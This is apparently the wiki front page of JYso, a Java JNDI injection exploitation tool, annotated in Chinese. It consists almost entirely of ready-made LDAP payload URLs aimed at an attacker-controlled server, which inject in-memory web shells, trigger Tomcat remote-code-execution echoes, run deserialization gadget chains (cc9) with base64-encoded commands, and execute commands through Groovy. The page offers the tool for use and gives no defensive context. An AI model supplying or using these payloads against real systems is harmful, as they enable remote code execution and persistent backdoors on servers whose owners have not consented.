# Welcome to the JYso wiki!

----------

+ Basic Queries

    + [JAVA-RCE-Echo](https://github.com/qi4L/JYso/wiki/4%E3%80%81JAVA-RCE-Echo)，其他参数与可用选项，详细说明

      ldap://127.0.0.1:1389/Basic/M-EX-TomcatEcho

    + [Java Mem Shell](https://github.com/qi4L/JYso/wiki/5%E3%80%81Java-Mem-Shell)，其他参数与可用选项，详细说明

      ldap://127.0.0.1:1389/Basic/EX-MS-TFMSFromJMX/shell/[base64_encoded_Parameters]

      参数同Gadget中一样，例如

      ldap://127.0.0.1:1389/Basic/EX-MS-TFMSFromJMX/shell/LWhrICJVc2VyLUFnZW50IiAtaHYgImFhYWF3d3ci

+ ELProcessor Queries

    + [JAVA-RCE-Echo](https://github.com/qi4L/JYso/wiki/4%E3%80%81JAVA-RCE-Echo)，其他参数与可用选项，详细说明

      ldap://127.0.0.1:1389/ELProcessor/M-EX-TomcatEcho

    + [Java Mem Shell](https://github.com/qi4L/JYso/wiki/5%E3%80%81Java-Mem-Shell)，其他参数与可用选项，详细说明

      ldap://127.0.0.1:1389/Basic/EX-MS-TFMSFromJMX/shell/[base64_encoded_Parameters]

      参数同Gadget中一样，例如

      ldap://127.0.0.1:1389/Basic/EX-MS-TFMSFromJMX/shell/LWhrICJVc2VyLUFnZW50IiAtaHYgImFhYWF3d3ci

+ Deserialize Queries

    + [Gadget](https://github.com/qi4L/JYso/wiki/6%E3%80%81Gadget)，其他参数与可用选项，详细说明

      ldap://127.0.0.1:1389/Deserialization/链子名/command/Base64/[base64_encoded_cmd]

    + 此处也可以直接打内存马，例如

      ldap://127.0.0.1:1389/Deserialization/cc9/command/Base64/RVgtTVMtVEZNU0Zyb21SZXF1ZXN0

    + 也可以直接打回显类，例如

      ldap://127.0.0.1:1389/Deserialization/cc9/command/Base64/RVgtVG9tY2F0RWNobw==

+ Groovy Queries

  ldap://127.0.0.1:1389/groovy/command/calc
